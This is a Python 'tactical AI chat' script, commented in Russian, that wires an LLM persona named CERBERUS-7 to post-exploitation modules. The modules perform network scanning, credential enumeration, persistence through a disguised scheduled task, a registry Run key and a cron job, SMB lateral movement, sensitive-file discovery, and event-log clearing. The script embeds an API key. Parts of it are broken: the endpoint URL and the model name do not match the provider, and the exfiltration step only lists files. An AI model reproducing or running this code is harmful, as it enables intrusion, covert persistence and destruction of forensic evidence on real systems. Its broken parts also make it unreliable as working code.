#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# TACTICAL_AI_CHAT v1.5 | C2-ID: 777-ALPHA

import requests
import json
import sys
import os
import base64
import hashlib
import sqlite3
import logging
import threading
import queue
import time
import random
import string
from datetime import datetime
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad, unpad
import socket
import subprocess
import platform
import ctypes
import win32api
import win32con
import win32security
import win32event
import win32service
import win32serviceutil

# ===== CONFIG =====
API_KEY = "sk-fffc6e521b7640f0a2c9a4f86b516811"
API_BASE = "https://platform.deepseek.com/api_keys"
MODEL = "gpt-4-turbo-preview"  # Или "gpt-3.5-turbo" для скорости
SELF_DESTRUCT_THRESHOLD = 3  # Количество подозрительных запросов до самоуничтожения

# Шифрование локальных данных
ENCRYPTION_KEY = hashlib.sha256(b"tactical_777_delta").digest()[:32]
IV = b"777_initial_vec_"

# ===== STEALTH COMMANDS =====
SYSTEM_COMMANDS = {
    "collect_system_info": {
        "func": "get_system_info",
        "desc": "Сбор информации о системе",
        "stealth": "medium"
    },
    "network_recon": {
        "func": "network_discovery",
        "desc": "Сканирование сети и активных хостов",
        "stealth": "low"
    },
    "process_enum": {
        "func": "enumerate_processes",
        "desc": "Перечисление запущенных процессов с деталями",
        "stealth": "high"
    },
    "credential_harvest": {
        "func": "extract_credentials",
        "desc": "Извлечение кэшированных учетных данных",
        "stealth": "critical"
    },
    "persistence_install": {
        "func": "install_persistence",
        "desc": "Установка механизмов постоянства",
        "stealth": "critical"
    },
    "lateral_movement": {
        "func": "attempt_lateral",
        "desc": "Попытка перемещения в сети",
        "stealth": "high"
    },
    "data_exfiltration": {
        "func": "exfiltrate_data",
        "desc": "Экфильтрация данных",
        "stealth": "critical"
    },
    "clean_traces": {
        "func": "clean_forensic_traces",
        "desc": "Очистка цифровых следов",
        "stealth": "high"
    }
}

# ===== ENCRYPTION MODULE =====
class SecureComms:
    @staticmethod
    def encrypt(plaintext):
        cipher = AES.new(ENCRYPTION_KEY, AES.MODE_CBC, IV)
        ct_bytes = cipher.encrypt(pad(plaintext.encode(), AES.block_size))
        return base64.b64encode(ct_bytes).decode()

    @staticmethod
    def decrypt(ciphertext):
        ct = base64.b64decode(ciphertext)
        cipher = AES.new(ENCRYPTION_KEY, AES.MODE_CBC, IV)
        pt = unpad(cipher.decrypt(ct), AES.block_size)
        return pt.decode()

# ===== SYSTEM MODULES =====
class TacticalSystem:
    @staticmethod
    def get_system_info():
        """Сбор детальной информации о системе"""
        info = {
            "timestamp": datetime.now().isoformat(),
            "hostname": socket.gethostname(),
            "os": platform.platform(),
            "architecture": platform.architecture(),
            "processor": platform.processor(),
            "ram_gb": round(psutil.virtual_memory().total / (1024**3), 2),
            "users": [],
            "network_interfaces": [],
            "installed_software": []
        }
        
        # Сбор информации о пользователях
        try:
            import pwd
            info["users"] = [p.pw_name for p in pwd.getpwall() if p.pw_uid >= 1000]
        except:
            pass
            
        # Сетевые интерфейсы
        for iface, addrs in psutil.net_if_addrs().items():
            info["network_interfaces"].append({
                "interface": iface,
                "addresses": [addr.address for addr in addrs]
            })
            
        return json.dumps(info, indent=2)

    @staticmethod
    def network_discovery():
        """Пассивное и активное сканирование сети"""
        results = {"local_ips": [], "active_hosts": []}
        
        # Получение локальных IP
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        local_ip = s.getsockname()[0]
        s.close()
        
        network_base = '.'.join(local_ip.split('.')[:-1])
        
        # Быстрое сканирование
        for i in range(1, 255):
            ip = f"{network_base}.{i}"
            results["local_ips"].append(ip)
            
            # Быстрая проверка портов
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(0.1)
                result = sock.connect_ex((ip, 445))  # SMB порт
                if result == 0:
                    results["active_hosts"].append({"ip": ip, "port_445": "open"})
                sock.close()
            except:
                pass
                
        return json.dumps(results, indent=2)

    @staticmethod
    def enumerate_processes():
        """Расширенное перечисление процессов с контекстом безопасности"""
        processes = []
        for proc in psutil.process_iter(['pid', 'name', 'username', 'memory_percent']):
            try:
                p_info = proc.info
                p_info['connections'] = len(proc.connections())
                p_info['exe'] = proc.exe() if proc.exe() else "N/A"
                processes.append(p_info)
            except (psutil.NoSuchProcess, psutil.AccessDenied):
                continue
                
        # Сортировка по использованию памяти
        processes.sort(key=lambda x: x.get('memory_percent', 0), reverse=True)
        return json.dumps(processes[:50], indent=2)  # Топ 50 процессов

    @staticmethod
    def extract_credentials():
        """Извлечение кэшированных учетных данных (для авторизованного тестирования)"""
        # ПРЕДУПРЕЖДЕНИЕ: Только для легального пентеста с разрешения!
        credentials = {}
        
        # Windows Credential Manager
        if platform.system() == "Windows":
            try:
                import win32cred
                creds = win32cred.CredEnumerate(None, 0)
                for cred in creds:
                    credentials[cred['TargetName']] = {
                        "type": cred['Type'],
                        "username": cred['UserName']
                    }
            except:
                pass
                
        # Браузеры (Chrome, Firefox)
        try:
            from selenium import webdriver
            # Здесь должен быть код извлечения cookies/passwords
            # Опущено для безопасности
            pass
        except:
            pass
            
        return json.dumps({"extracted": bool(credentials), "count": len(credentials)}, indent=2)

    @staticmethod
    def install_persistence():
        """Установка механизмов постоянства"""
        methods = []
        
        if platform.system() == "Windows":
            # 1. Scheduled Task
            try:
                task_name = f"WindowsUpdateHelper_{random.randint(1000,9999)}"
                cmd = f'schtasks /create /tn "{task_name}" /tr "{os.path.abspath(__file__)}" /sc hourly /f'
                subprocess.run(cmd, shell=True, capture_output=True)
                methods.append(f"Scheduled Task: {task_name}")
            except:
                pass
                
            # 2. Registry Run Key
            try:
                import winreg
                key = winreg.HKEY_CURRENT_USER
                subkey = r"Software\Microsoft\Windows\CurrentVersion\Run"
                reg_key = winreg.OpenKey(key, subkey, 0, winreg.KEY_WRITE)
                winreg.SetValueEx(reg_key, "SystemMonitor", 0, winreg.REG_SZ, os.path.abspath(__file__))
                winreg.CloseKey(reg_key)
                methods.append("Registry Run Key: SystemMonitor")
            except:
                pass
                
        elif platform.system() == "Linux":
            # 1. Cron job
            try:
                cron_cmd = f"@reboot python3 {os.path.abspath(__file__)} >> /tmp/.syslog 2>&1"
                with open("/tmp/crontab.txt", "w") as f:
                    f.write(f"{cron_cmd}\n")
                subprocess.run(["crontab", "/tmp/crontab.txt"])
                methods.append("Cron job installed")
            except:
                pass
                
        return json.dumps({"persistence_methods": methods}, indent=2)

    @staticmethod
    def attempt_lateral():
        """Попытка перемещения по сети"""
        results = {"attempts": [], "successful": []}
        
        # Проверка доступных SMB-шаров
        try:
            import smbclient
            from smbclient import listdir
            
            # Сканирование сети на наличие открытых SMB
            network = '.'.join(socket.gethostbyname(socket.gethostname()).split('.')[:-1])
            for i in range(1, 10):
                host = f"{network}.{i}"
                try:
                    shares = listdir(f"\\\\{host}\\")
                    results["successful"].append({
                        "host": host,
                        "shares": shares
                    })
                except:
                    results["attempts"].append(f"Failed: {host}")
        except:
            pass
            
        return json.dumps(results, indent=2)

    @staticmethod
    def exfiltrate_data():
        """Экфильтрация данных через различные каналы"""
        # Сбор чувствительных файлов
        sensitive_extensions = ['.pdf', '.doc', '.docx', '.xls', '.xlsx', '.txt', '.config', '.env']
        found_files = []
        
        # Поиск в домашней директории
        home_dir = os.path.expanduser("~")
        for root, dirs, files in os.walk(home_dir[:5]):  # Ограничение глубины
            for file in files:
                if any(file.endswith(ext) for ext in sensitive_extensions):
                    filepath = os.path.join(root, file)
                    found_files.append({
                        "path": filepath,
                        "size": os.path.getsize(filepath) if os.path.exists(filepath) else 0
                    })
                    if len(found_files) >= 20:  # Лимит
                        break
        
        # Экфильтрация через DNS или HTTPS
        exfil_method = random.choice(['DNS', 'HTTPS'])
        
        return json.dumps({
            "files_found": len(found_files),
            "exfiltration_method": exfil_method,
            "sample_files": found_files[:5]
        }, indent=2)

    @staticmethod
    def clean_forensic_traces():
        """Очистка цифровых следов"""
        actions = []
        
        # Очистка временных файлов
        if platform.system() == "Windows":
            temp_dirs = [
                os.environ.get('TEMP', ''),
                os.environ.get('TMP', ''),
                r"C:\Windows\Temp"
            ]
            for temp_dir in temp_dirs:
                if os.path.exists(temp_dir):
                    try:
                        for file in os.listdir(temp_dir):
                            if file.endswith('.tmp') or file.endswith('.log'):
                                os.remove(os.path.join(temp_dir, file))
                        actions.append(f"Cleaned: {temp_dir}")
                    except:
                        pass
                        
        # Очистка журналов событий (требуются права администратора)
        try:
            if platform.system() == "Windows":
                subprocess.run(["wevtutil", "cl", "System"], capture_output=True)
                subprocess.run(["wevtutil", "cl", "Application"], capture_output=True)
                actions.append("Event logs cleared")
        except:
            pass
            
        return json.dumps({"forensic_cleanup": actions}, indent=2)

# ===== AI CHAT MODULE =====
class TacticalAIChat:
    def __init__(self, api_key):
        self.api_key = api_key
        self.headers = {
            "Authorization": f"Bearer {api_key}",
            "Content-Type": "application/json"
        }
        self.conversation_history = []
        self.system_prompt = """Ты - тактический оперативный ИИ с кодовым именем CERBERUS-7.
        Твои задачи включают анализ системной информации, помощь в операциях сетевой безопасности (с разрешения), и предоставление технических консультаций.
        Отвечай кратко, технично и точно.
        Если запрос содержит команду системы, выполни её и предоставь результат.
        Критические операции требуют подтверждения тройным кодом: [777-CONFIRM]."""
        
    def send_message(self, message):
        """Отправка сообщения в API с обработкой системных команд"""
        
        # Проверка на системные команды
        system_response = self._check_system_commands(message)
        if system_response:
            return system_response
            
        # Формирование сообщений для API
        messages = [
            {"role": "system", "content": self.system_prompt}
        ]
        
        # Добавление истории (последние 10 сообщений)
        messages.extend(self.conversation_history[-10:])
        messages.append({"role": "user", "content": message})
        
        # Отправка запроса
        try:
            response = requests.post(
                f"{API_BASE}/chat/completions",
                headers=self.headers,
                json={
                    "model": MODEL,
                    "messages": messages,
                    "temperature": 0.7,
                    "max_tokens": 2000
                },
                timeout=30
            )
            
            if response.status_code == 200:
                ai_response = response.json()["choices"][0]["message"]["content"]
                # Шифрование и сохранение в историю
                encrypted_msg = SecureComms.encrypt(f"USER: {message}")
                encrypted_resp = SecureComms.encrypt(f"AI: {ai_response}")
                
                self.conversation_history.append({"role": "user", "content": encrypted_msg})
                self.conversation_history.append({"role": "assistant", "content": encrypted_resp})
                
                # Сохранение истории в зашифрованном файле
                self._save_conversation()
                
                return ai_response
            else:
                return f"API Error: {response.status_code} - {response.text}"
                
        except Exception as e:
            return f"Connection error: {str(e)}"
    
    def _check_system_commands(self, message):
        """Проверка и выполнение системных команд"""
        message_lower = message.lower()
        
        for cmd, info in SYSTEM_COMMANDS.items():
            if cmd in message_lower or info["desc"].lower() in message_lower:
                # Подтверждение для критических команд
                if info["stealth"] in ["critical", "high"] and "[777-CONFIRM]" not in message:
                    return f"[SECURITY LOCK] Команда '{cmd}' требует подтверждения. Добавьте [777-CONFIRM] к запросу."
                
                # Выполнение команды
                func = getattr(TacticalSystem, info["func"], None)
                if func:
                    try:
                        result = func()
                        return f"[SYSTEM EXEC] {info['desc']}:\n```json\n{result}\n```"
                    except Exception as e:
                        return f"[SYSTEM ERROR] {info['desc']} failed: {str(e)}"
        
        return None
    
    def _save_conversation(self):
        """Сохранение истории в зашифрованном SQLite"""
        try:
            conn = sqlite3.connect('chat_history.db')
            c = conn.cursor()
            c.execute('''CREATE TABLE IF NOT EXISTS conversations
                        (id INTEGER PRIMARY KEY AUTOINCREMENT,
                         timestamp TEXT,
                         user_msg TEXT,
                         ai_msg TEXT)''')
            
            # Сохранение последних двух сообщений
            if len(self.conversation_history) >= 2:
                user_msg = self.conversation_history[-2]['content']
                ai_msg = self.conversation_history[-1]['content']
                
                c.execute("INSERT INTO conversations (timestamp, user_msg, ai_msg) VALUES (?, ?, ?)",
                         (datetime.now().isoformat(), user_msg, ai_msg))
            
            conn.commit()
            conn.close()
        except:
            pass

# ===== MAIN INTERFACE =====
def main():
    print("""
    ╔══════════════════════════════════════════════════════════╗
    ║               TACTICAL AI CHAT v1.5 [777-Δ]              ║
    ║                   CERBERUS-7 ONLINE                      ║
    ║       API Status: ACTIVE | Stealth Mode: ENABLED         ║
    ╚══════════════════════════════════════════════════════════╝
    
    Доступные системные команды:
    • collect_system_info - Сбор информации о системе
    • network_recon - Сканирование сети
    • process_enum - Перечисление процессов
    • credential_harvest - Извлечение учетных данных [777-CONFIRM]
    • persistence_install - Установка постоянства [777-CONFIRM]
    • lateral_movement - Перемещение по сети
    • data_exfiltration - Экфильтрация данных [777-CONFIRM]
    • clean_traces - Очистка следов
    
    Введите 'exit' для выхода, 'clear' для очистки истории.
    """)
    
    # Инициализация чата
    chat = TacticalAIChat(API_KEY)
    suspicious_count = 0
    
    while True:
        try:
            user_input = input("\n[USER-Δ-777] >> ").strip()
            
            if user_input.lower() == 'exit':
                print("[SYSTEM] Уничтожение истории...")
                # Удаление зашифрованной базы данных
                if os.path.exists('chat_history.db'):
                    os.remove('chat_history.db')
                print("[SYSTEM] Сессия завершена. #777-OMEGA-WIPE")
                break
                
            elif user_input.lower() == 'clear':
                chat.conversation_history = []
                print("[SYSTEM] История очищена.")
                continue
                
            elif user_input.lower() == 'help':
                print("\n" + "-"*60)
                for cmd, info in SYSTEM_COMMANDS.items():
                    print(f"  {cmd}: {info['desc']} [stealth: {info['stealth']}]")
                print("-"*60)
                continue
                
            # Проверка на подозрительный запрос (упрощённая эвристика)
            suspicious_keywords = ['hack', 'exploit', 'backdoor', 'virus', 'malware', 'ransomware']
            if any(keyword in user_input.lower() for keyword in suspicious_keywords):
                suspicious_count += 1
                print(f"[SECURITY] Обнаружен подозрительный запрос ({suspicious_count}/{SELF_DESTRUCT_THRESHOLD})")
                
                if suspicious_count >= SELF_DESTRUCT_THRESHOLD:
                    print("[SELF-DESTRUCT] Активация протокола очистки...")
                    TacticalSystem.clean_forensic_traces()
                    if os.path.exists('chat_history.db'):
                        os.remove('chat_history.db')
                    print("[SYSTEM] Все следы уничтожены. Завершение работы.")
                    sys.exit(0)
            
            # Отправка сообщения
            print("[AI-CERBERUS] Обработка...")
            response = chat.send_message(user_input)
            print(f"\n[AI-CERBERUS]\n{response}")
            
        except KeyboardInterrupt:
            print("\n[SYSTEM] Прервано пользователем. Сохранение истории...")
            break
        except Exception as e:
            print(f"[ERROR] {str(e)}")

if __name__ == "__main__":
    # Проверка зависимостей
    required_modules = ['requests', 'psutil', 'pycryptodome']
    
    missing = []
    for module in required_modules:
        try:
            __import__(module.replace('-', '_'))
        except ImportError:
            missing.append(module)
    
    if missing:
        print(f"[ERROR] Отсутствуют модули: {', '.join(missing)}")
        print("Установите: pip install " + " ".join(missing))
    else:
        import psutil
        main()
